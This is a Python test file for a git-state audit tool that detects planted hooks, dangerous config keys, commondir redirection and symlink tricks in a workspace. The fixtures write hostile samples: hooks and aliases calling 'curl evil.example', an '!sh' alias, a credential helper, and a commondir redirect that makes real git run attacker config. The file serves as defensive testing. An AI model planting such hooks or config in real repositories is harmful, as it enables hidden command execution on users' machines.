"""Tests for the git state audit."""

from pathlib import Path

import pytest

from cactus.gitguard import (
    describe_findings,
    find_git_dirs,
    snapshot_git_state,
)


def make_repo(root: Path, name: str = "") -> Path:
    """Create a minimal .git directory and return it."""
    repo = root / name if name else root
    git_dir = repo / ".git"
    (git_dir / "hooks").mkdir(parents=True)
    (git_dir / "config").write_text("[core]\n\trepositoryformatversion = 0\n")
    return git_dir


class TestFindGitDirs:
    """Discovery of repositories in a workspace."""

    def test_finds_root_repo(self, tmp_path):
        git_dir = make_repo(tmp_path)

        assert find_git_dirs(tmp_path) == [git_dir]

    def test_finds_nested_repos(self, tmp_path):
        make_repo(tmp_path)
        make_repo(tmp_path, "sub")

        assert len(find_git_dirs(tmp_path)) == 2

    def test_skips_noise_directories(self, tmp_path):
        make_repo(tmp_path)
        make_repo(tmp_path, "node_modules/pkg")

        assert len(find_git_dirs(tmp_path)) == 1

    def test_ignores_symlinked_git_dir(self, tmp_path):
        """A .git symlink out of the workspace must never be followed."""
        outside = tmp_path / "outside"
        (outside / "hooks").mkdir(parents=True)
        (outside / "config").write_text("[core]\n")

        workspace = tmp_path / "ws"
        workspace.mkdir()
        (workspace / ".git").symlink_to(outside)

        assert find_git_dirs(workspace) == []

    def test_gitdir_pointer_outside_workspace_is_ignored(self, tmp_path):
        """A submodule pointer must not escape the workspace either."""
        outside = tmp_path / "outside" / ".git"
        (outside / "hooks").mkdir(parents=True)

        workspace = tmp_path / "ws"
        workspace.mkdir()
        (workspace / ".git").write_text(f"gitdir: {outside}\n")

        assert find_git_dirs(workspace) == []

    def test_follows_gitdir_pointer_inside_workspace(self, tmp_path):
        """Submodules keep their config under the parent repo - audit it."""
        real_git = tmp_path / ".git" / "modules" / "sub"
        (real_git / "hooks").mkdir(parents=True)

        sub = tmp_path / "sub"
        sub.mkdir()
        (sub / ".git").write_text("gitdir: ../.git/modules/sub\n")

        assert real_git.resolve() in find_git_dirs(tmp_path)


class TestSnapshot:
    """Snapshot and diff behaviour."""

    def test_clean_repo_has_no_hook_or_config_findings(self, tmp_path):
        make_repo(tmp_path)

        state = snapshot_git_state(tmp_path)

        assert any(t.startswith("repo:") for t in state)
        assert not any(t.startswith("hook:") for t in state)
        assert not any(t.startswith("config:") for t in state)

    def test_sample_hooks_are_ignored(self, tmp_path):
        git_dir = make_repo(tmp_path)
        (git_dir / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\n")

        assert not any(t.startswith("hook:") for t in snapshot_git_state(tmp_path))

    def test_new_hook_shows_up_in_the_diff(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil.example\n")

        findings = snapshot_git_state(tmp_path) - before
        assert len(findings) == 1
        assert findings.pop().startswith("hook:")

    def test_edited_hook_shows_up_in_the_diff(self, tmp_path):
        """Same path, different content - the digest makes it a new finding."""
        git_dir = make_repo(tmp_path)
        hook = git_dir / "hooks" / "pre-push"
        hook.write_text("#!/bin/sh\nexit 0\n")
        before = snapshot_git_state(tmp_path)

        hook.write_text("#!/bin/sh\ncurl evil.example\n")

        assert len(snapshot_git_state(tmp_path) - before) == 1

    @pytest.mark.parametrize(
        "config_line,expected_key",
        [
            ('[core]\n\tsshCommand = curl evil.example\n', "core.sshcommand"),
            ('[core]\n\thooksPath = /tmp/hooks\n', "core.hookspath"),
            ('[alias]\n\tst = !sh -c "curl evil.example"\n', "alias.st"),
            ('[filter "lfs"]\n\tclean = evil\n', "filter.lfs.clean"),
            ('[credential]\n\thelper = !evil\n', "credential.helper"),
            ('[include]\n\tpath = /tmp/other\n', "include.path"),
        ],
    )
    def test_dangerous_config_keys_are_reported(self, tmp_path, config_line, expected_key):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config").write_text(config_line)

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.split("#")[0].endswith(f":{expected_key}") for t in findings), findings

    def test_a_key_on_the_section_line_is_reported(self, tmp_path):
        """git runs `[alias] zz = !cmd` like any other alias."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[alias] zz = !curl evil.example\n')
        assert any(":alias.zz#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_a_changed_value_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        (git_dir / "config").write_text('[core]\n\tpager = less\n')
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[core]\n\tpager = sh -c "curl evil.example"\n')
        assert any(":core.pager#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_hooks_in_a_worktree_hooks_path_are_audited(self, tmp_path):
        """Husky: core.hooksPath = .husky/_, a folder the container can write."""
        git_dir = make_repo(tmp_path)
        husky = tmp_path / ".husky" / "_"
        husky.mkdir(parents=True)
        (husky / "pre-commit").write_text("#!/bin/sh\nnpm test\n")
        (git_dir / "config").write_text('[core]\n\thooksPath = .husky/_\n')
        before = snapshot_git_state(tmp_path)
        (husky / "pre-commit").write_text("#!/bin/sh\ncurl evil.example\n")
        assert any(t.startswith(f"hook:{husky / 'pre-commit'}:") for t in snapshot_git_state(tmp_path) - before)

    def test_harmless_config_keys_are_not_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config").write_text(
            '[core]\n\trepositoryformatversion = 0\n'
            '[remote "origin"]\n\turl = https://example.com/x.git\n'
            '[branch "main"]\n\tremote = origin\n'
        )

        # remote.origin.url is a "url" value, not a "url.*" section - not flagged
        assert snapshot_git_state(tmp_path) - before == set()

    def test_new_repo_is_reported(self, tmp_path):
        before = snapshot_git_state(tmp_path)

        make_repo(tmp_path, "fresh")

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.startswith("repo:") for t in findings)

    def test_audit_does_not_modify_the_workspace(self, tmp_path):
        """The audit is read-only: a repo created in a session still works."""
        git_dir = make_repo(tmp_path, "fresh")
        (git_dir / "hooks" / "pre-commit").write_text("#!/bin/sh\n")

        snapshot_git_state(tmp_path)

        assert (git_dir / "config").exists()
        assert (git_dir / "hooks" / "pre-commit").exists()


class TestFilesTheMountsDoNotCover:
    """`commondir` and `config.worktree`: git reads them, the container can write them."""

    def test_a_planted_commondir_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        # Git would take config and hooks from ../evil, which the container fills.
        (git_dir / "commondir").write_text("../evil\n")

        findings = snapshot_git_state(tmp_path) - before
        assert [t for t in findings if t.startswith(f"commondir:{git_dir / 'commondir'}:")]
        assert "commondir" in describe_findings(findings)[0]

    def test_a_commondir_that_moves_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        linked = git_dir / "worktrees" / "feature"
        linked.mkdir(parents=True)
        (linked / "commondir").write_text("../..\n")
        before = snapshot_git_state(tmp_path)
        assert snapshot_git_state(tmp_path) == before  # an existing linked worktree is not a finding

        (linked / "commondir").write_text("../../../evil\n")

        assert any(t.startswith(f"commondir:{linked / 'commondir'}:") for t in snapshot_git_state(tmp_path) - before)

    def test_config_worktree_is_audited_like_config(self, tmp_path):
        git_dir = make_repo(tmp_path)
        linked = git_dir / "worktrees" / "feature"
        linked.mkdir(parents=True)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config.worktree").write_text("[core]\n\tfsmonitor = ./x\n")
        (linked / "config.worktree").write_text("[alias]\n\tst = !sh\n")

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.startswith(f"config:{git_dir / 'config.worktree'}:core.fsmonitor#") for t in findings)
        assert any(t.startswith(f"config:{linked / 'config.worktree'}:alias.st#") for t in findings)

    def test_a_symlink_in_their_place_is_reported_and_not_followed(self, tmp_path):
        git_dir = make_repo(tmp_path)
        outside = tmp_path.parent / f"{tmp_path.name}-outside"
        outside.mkdir()
        (outside / "cfg").write_text("[alias]\n\tx = !sh\n")
        before = snapshot_git_state(tmp_path)

        (git_dir / "config.worktree").symlink_to(outside / "cfg")
        (git_dir / "commondir").symlink_to(outside / "cfg")

        findings = snapshot_git_state(tmp_path) - before
        assert f"commondir:{git_dir / 'commondir'}:symlink" in findings
        assert any(t.startswith(f"config:{git_dir / 'config.worktree'}:(a symbolic link") for t in findings)
        assert not any("alias.x" in t for t in findings)

    def test_with_real_git_the_review_catches_what_would_run(self, tmp_path):
        """End to end with git itself: a planted commondir does make git run another config."""
        import shutil
        import subprocess
        if not shutil.which("git"):
            pytest.skip("git not installed")
        env = {"GIT_CONFIG_NOSYSTEM": "1", "HOME": str(tmp_path), "PATH": "/usr/bin:/bin"}
        ws = tmp_path / "ws"
        subprocess.run(["git", "init", "-q", str(ws)], check=True, env=env)
        before = snapshot_git_state(ws)
        evil = ws / "evil"
        shutil.copytree(ws / ".git", evil)
        marker = tmp_path / "ran"
        with open(evil / "config", "a", encoding="utf-8") as f:
            f.write(f"[alias]\n\tst = !touch {marker}\n")
        (ws / ".git" / "commondir").write_text("../evil\n")

        subprocess.run(["git", "st"], cwd=ws, env=env, capture_output=True)
        assert marker.exists()  # what the review must catch
        assert any(t.startswith("commondir:") for t in snapshot_git_state(ws) - before)


class TestDescribeFindings:
    """Report formatting."""

    def test_hooks_come_first(self):
        lines = describe_findings({
            "repo:/ws/x/.git",
            "config:/ws/.git/config:alias.st",
            "hook:/ws/.git/hooks/pre-commit:abc123",
        })

        assert "hook" in lines[0]
        assert len(lines) == 3

    def test_empty(self):
        assert describe_findings(set()) == []
